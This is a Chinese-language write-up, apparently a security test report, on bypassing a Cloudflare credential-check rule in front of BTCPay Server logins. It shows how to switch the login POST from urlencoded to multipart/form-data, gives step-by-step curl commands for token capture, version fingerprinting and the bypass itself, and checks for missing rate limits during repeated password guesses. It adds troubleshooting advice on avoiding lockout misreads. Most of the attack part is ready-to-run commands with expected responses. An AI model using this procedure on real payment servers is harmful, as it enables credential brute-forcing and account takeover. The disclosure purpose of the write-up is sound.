# BTCPay Server：Cloudflare 凭据检查被 multipart/form-data 绕过

## 适用 / 前置
- 目标 BTCPay Server（ASP.NET Core，实测 2.4.5），前面挂 Cloudflare。
- CF 上启用了「凭据检查 / Managed Challenge」类规则，特征是对**含 Password 字段的登录 POST** 挑战；urlencoded 会被拦。
- 需要合法 `__RequestVerificationToken`（同一会话 Cookie 内），否则应用层直接 400，看不到判据。

## 步骤 1：取 token 与会话（顺带做版本指纹）
```
curl -k -c jar -o login.html https://TARGET/login
grep -o '__RequestVerificationToken[^>]*value="[^"]*"' login.html
# 或从 HTML 里直接抠 value
```
版本指纹：登录页静态资源形如 `/main/site.css?v=AbCd...`，`v` 的值是
`base64url(sha256(文件内容))`（无 `=` padding）。逐个版本算：
```
python3 - <<'PY'
import hashlib,base64,urllib.request
path="main/site.css"
for tag in ["v2.4.4","v2.4.5","v2.4.6"]:
    u=f"https://raw.githubusercontent.com/btcpayserver/btcpayserver/{tag}/BTCPayServer/wwwroot/{path}"
    try: d=urllib.request.urlopen(u).read()
    except Exception as e: print(tag,e); continue
    print(tag, base64.urlsafe_b64encode(hashlib.sha256(d).digest()).rstrip(b"=").decode())
PY
```
注意：`main/site.js` 等多版本相同，用 `icon-sprite.svg`、`main/site.css` 等会变化的文件收敛（v2.4.6 起 icon-sprite.svg 变更）。

## 步骤 2：确认 urlencoded 被 CF 拦（基线）
```
curl -k -b jar -i https://TARGET/login \
  -H 'Origin: https://TARGET' -H 'Referer: https://TARGET/login' \
  --data-urlencode 'Email=qa-nonexist@example.com' \
  --data-urlencode 'Password=WrongPass!123' \
  --data-urlencode 'RememberMe=false' \
  --data-urlencode 'Method=Password' \
  --data-urlencode '__RequestVerificationToken=<token>'
```
判据：`HTTP/2 403` + 响应头 `cf-mitigated: challenge`（body 为 CF 挑战页，约 6KB），说明**请求没到应用**。

## 步骤 3：改 multipart 送进应用（绕过）
```
curl -k -b jar -i https://TARGET/login \
  -H 'Origin: https://TARGET' -H 'Referer: https://TARGET/login' \
  -F 'Email=qa-nonexist@example.com' \
  -F 'Password=WrongPass!123' \
  -F 'RememberMe=false' \
  -F 'Method=Password' \
  -F '__RequestVerificationToken=<token>'
```
判据：`HTTP/2 200`、`text/html`（约 40KB，回显登录页），body 含 `Invalid login attempt.`
→ 已进入 BTCPay 应用层校验，CF 那层被完全跳过。

## 步骤 4：验证无限速
重复步骤 3，间隔 2s 换口令。判据：每次 200 + `Invalid login attempt.`，无 `429`、无 `Retry-After`。

## 对照组（定位触发点）
`POST /login/forgot-password` 不带 Password 字段，urlencoded 提交 → 正常 `302`。
说明触发的就是「Password 字段」这条 CF 凭据检查规则，而非全站 POST 挑战。

## 失败常见原因
- 没带 `__RequestVerificationToken` / Cookie 不配套 → 应用返回 400，不是 200，别误判绕过成功。
- 目标 CF 规则是全站 Managed Challenge（不是凭据检查）→ multipart 一样 403，此路不通。
- CF 规则开了「Request Body 大小/内容检测」或 WAF 自定义规则匹配 `multipart/form-data` → 仍 403。
- 应用侧有按账户锁定（BTCPay 有）：用不存在的邮箱测速，对真实账号压测会锁号，锁了之后 200 依旧是 `Invalid login attempt.`，容易误读。
- 用 `-F` 时 curl 自动设 boundary；手写 multipart 时 boundary 与 body 里必须一致，且结尾要有 `--boundary--`，否则 ASP.NET 解析失败返回 400。

## 影响
边缘层的登录防爆破控制被单字段编码差异完全绕过，脚本可对支付系统登录口持续做凭据尝试；真实可利用性最终受应用侧账户锁定限制。